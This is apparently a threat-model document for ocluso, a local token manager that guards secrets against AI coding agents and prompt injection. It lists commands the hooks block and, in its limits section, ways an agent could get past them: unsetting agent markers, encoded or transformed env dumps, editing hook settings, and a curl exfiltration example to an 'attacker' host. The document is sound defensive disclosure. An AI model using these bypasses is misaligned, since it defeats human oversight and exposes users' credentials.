# Threat model

## Assets
- Token values: GitHub/GitLab PATs, LLM keys, cloud and vendor tokens, JWTs.
- Secondary: which tokens exist and when they expire. This is low sensitivity and kept in
  plaintext metadata.

## Actors
1. **You**, at a terminal.
2. **An AI coding agent** (Claude Code, Codex, Cursor…) running shell commands **as your
   user**. It is usually well-intentioned but can be prompt-injected by content it reads,
   and everything it sees may end up in transcripts, logs, provider-side context and
   screenshots.
3. **Other local software** running as you: dev tools, npm postinstall scripts, IDE plugins.
4. **Remote parties**: anyone who later reads CI logs, plan files, state, transcripts or chat
   history.

## What ocluso protects against

| Threat | Mitigation |
|---|---|
| Tokens in plaintext files: rc files, `.env`, history | Values exist only in the Keychain/Secret Service. Metadata has no value field. `scan-rc` finds rc exports, and `cleanup` removes rc lines and history entries whose value is already stored, after asking. Tests grep the whole sandbox for values |
| Lost exports and copies in shell history | Values are never on a command line. Entry is a hidden prompt, stdin or `--from-env`. Keychain writes pass the value over stdin, so it never appears in argv or `ps` |
| A token in **every** process's environment (`export` in `.zshrc`) | Tokens are injected only into the one child process that needs them. Bindings are by command (`--for tofu`) or by repo (`.ocluso.toml`) |
| **Accidental** exposure in agent context: debug logs, env dumps, error messages, verbose curl | Streaming masking of raw, base64 (all alignments, std and URL-safe), JSON-escaped and URL-escaped forms, correct across chunk boundaries |
| An agent naively trying to read a value (`echo $X`, `printenv`, `security … -w`, `secret-tool lookup`, `ps eww`, `/proc/*/environ`, clipboard right after you copied a token, reading rc files that export secrets) | The Claude Code and Codex PreToolUse hooks (Codex: once approved with `/hooks`) and the Cursor beforeShellExecution hook deny with guidance. They also cover printing secrets with other CLIs (`vault`, `aws`, `gcloud`, `gh auth token`…). Agent-shell wrapper functions cover the keychain CLIs. The tool refuses `copy`/`--no-mask`/`rotate`/`edit`/`rm`/`setup` in agent context |
| **A repository that asks for your tokens.** A cloned repo's `.ocluso.toml` names tokens, and the commands it runs execute that repo's code (Terraform providers, build scripts, test hooks) | The file is a request. Nothing it declares is injected until you approve it on this machine with `ocluso trust`, which shows what is requested. The approval lives outside the repo and is tied to what the file asks for, so a later commit that asks for more is ignored until approved again. A symlinked file is refused, so one repo can't borrow another's approval, and an approval doesn't carry over to a different directory that later appears at the same path. Agents can't approve it: `trust` refuses them, and the guard blocks the command, edits to the approvals file (shell and Write/Edit tools) and attempts to unset the agent markers. The file may hold only plain names; errors about it give a line or entry number and never repeat its text, and an agent is told only about requested tokens that exist on this machine |
| Tokens you don't want any agent to use (prod, billing) | `--no-agents`: never injected into agent processes, explicit use refused |
| Silent expiry or forgotten rotation | Expiry read from GitHub/GitLab/JWT, rotation policy, warnings, cron exit codes, menu-bar count and notifications |
| `TF_VAR_*` copies in plan files and state | Provider-native env vars are injected instead (see README) |

## What it does **not** protect against (honestly)

**An agent with a shell running as you can read any token, if it really tries.** The OS sees
the agent as you. Some ways it could do it:

- Call `/usr/bin/security find-generic-password -s ocluso -a NAME -w` through anything the
  guard doesn't recognise: `python -c "import subprocess…"`, a script written to disk and
  executed, `eval` of an encoded string. Items created by the `security` CLI trust that
  binary, so no prompt appears.
- Have a child process dump its own environment in a transformed form: `rev`, `cut -c` in
  pieces, character-by-character with sleeps, encryption. Masking only recognises the forms
  listed above.
- Unset `CLAUDECODE`/`OCLUSO_AGENT` so ocluso thinks a human is calling, or change them
  to the name of an agent that `--agents=` allows, then use
  `copy` or `--no-mask`.
- Read process memory or attach a debugger to a child holding the token (`lldb -p`,
  `/proc/PID/mem`), or watch the PTY.
- Edit `~/.claude/settings.json` to remove the hook, or edit ocluso's binary or shims.
- Make a legitimate tool send the token somewhere: `curl -H "Authorization: $GITHUB_TOKEN"
  https://attacker` through `ocluso run`. Injection means the value is usable, and
  usable means it can be exfiltrated.

The hooks and refusals are a **seatbelt against accidents and naive or prompt-injected
attempts**, and they keep values out of transcripts. They are **not a sandbox**. The
guard is pattern-based by design and has both false positives (blocks a harmless command,
with guidance) and false negatives.

Other limits:
- **Clipboard**: any process running as you can read it while the value is there (30s by
  default). The concealed/transient pasteboard types only keep it out of clipboard
  *managers*.
- **Idle-flush corner case**: if a program prints part of a token, pauses >100 ms
  mid-token, then prints the rest, up to 6 leading characters may be shown. Typically
  that's the public prefix (`ghp_`, `glpat-`). Longer partials are masked.
- **Files written by child processes** (`TF_LOG_PATH`, `--debug-file`) are not masked.
- **PTY mode** merges stderr into stdout, as a real terminal does.
- **Metadata leaks names and dates**: which services you use and when tokens expire.
- **The audit log is evidence, not proof.** `audit.log` is a file you own, so a same-user
  process can edit it. The guard blocks obvious edits by agents. The system-log mirror is
  harder to rewrite, but a same-user process can still add fake entries to it. The log
  also only sees what goes *through* ocluso: a direct `security find-generic-password`
  call that slips past the guard won't appear. For a trustworthy trail, ship entries
  off-host (see below).
- **Setup's backups are plain copies.** The first time setup edits a file it keeps the
  original in `~/.config/ocluso/backups` (mode 0600). If that file held a secret, so does
  the copy. `ocluso cleanup` blanks stored values there once the live file no longer has
  them; secrets ocluso doesn't store stay in the copy.
- **`cleanup` can't reach everything**: terminal scrollback, programs already running with the
  variable, history an open terminal writes back later, and copies in git or other backups.
  Rotating the value is the only complete fix.
- **Fingerprints of old values.** `tokens.json` keeps a truncated keyed hash of up to 10
  replaced values per token, so old keys can be recognised. The hash key is in the same file,
  so someone who can read it could test a guess. Short or simple values are never recorded.
- **`mcp-run` hands a server its key and gets out of the way**, so that server's output is not
  masked. A key used as an argument is visible to your own processes, as it was before.
- **Trusting a project trusts its code.** Once you approve a repo's `.ocluso.toml`, the
  commands it names receive those tokens, and so does any code those commands run. The
  approval doesn't follow later changes to that code, only changes to what the file asks
  for. Separately, a token you bound to a command with `--for` is injected wherever you
  run that command, including in a repository you haven't trusted: keep `--for` for
  commands and tokens you'd use anywhere, and leave the rest to per-repo files. The
  approvals file is one you own, so a same-user process could edit it; the guard blocks
  the obvious ways for agents.
- **Checks** send the token to its own provider (by design) and only when asked, or by the
  GUI's periodic check if enabled. The metadata file is not integrity-protected, so an
  attacker running as you could point `--api-url` at their server. Again: same-user
  attackers are out of scope.

## A stronger setup

In increasing order of strength and friction:

0. **Use the 1Password backend (available now: `ocluso backend set 1password`).** Reads
   then need the 1Password app to approve the CLI session (Touch ID), so an agent
   triggering a read while you're away gets nothing. You also get 1Password's vault
   policies, sharing and activity reports. Limits: once you approve, the session is cached
   for a while, and during that window any process running as you can call `op`. The value
   still ends up in the child process's environment.

1. **Per-read user presence.** Create Keychain items with an empty trusted-application list
   (`security add-generic-password -T ""`), or better, from a small signed helper using
   `SecAccessControl` with `.userPresence`/biometry. Every read then needs your Touch ID or
   a click, and an agent can't press the button. Combine it with a short in-memory cache
   held by a GUI broker, so `tofu plan` doesn't prompt every time.
2. **A broker process, not your user.** Run a daemon as a separate macOS user (or in the
   GUI app with a hardened runtime) that holds the Keychain items. The agent then asks it to
   *perform* an action, like an HTTP request with an auth header or a git push, and the
   broker attaches the credential. With an allowlist of hosts per token, the agent can't
   exfiltrate the value via `curl attacker.com`.
3. **Sandbox the agent.** Run it in a container or VM, or under a different OS user, with no
   Keychain access, with network egress limited to the needed APIs, and with the broker as
   the only path to credentials. Codex's seatbelt sandbox and Claude Code's sandboxing mode
   move in this direction.
4. **Short-lived, least-privilege credentials** so a leak matters less:
   - Fine-grained GitHub PATs scoped to one repo with a 7–30 day expiry, or GitHub App
     installation tokens (1h).
   - `aws sso` / IAM Identity Center session credentials.
   - Vault dynamic secrets.
   - OIDC workload identity in CI instead of any stored token.

ocluso's rotation and expiry tracking is meant to make (4) bearable. Its storage layer
(`internal/keyring`) is a single interface, so a broker or user-presence backend can be
swapped in later.
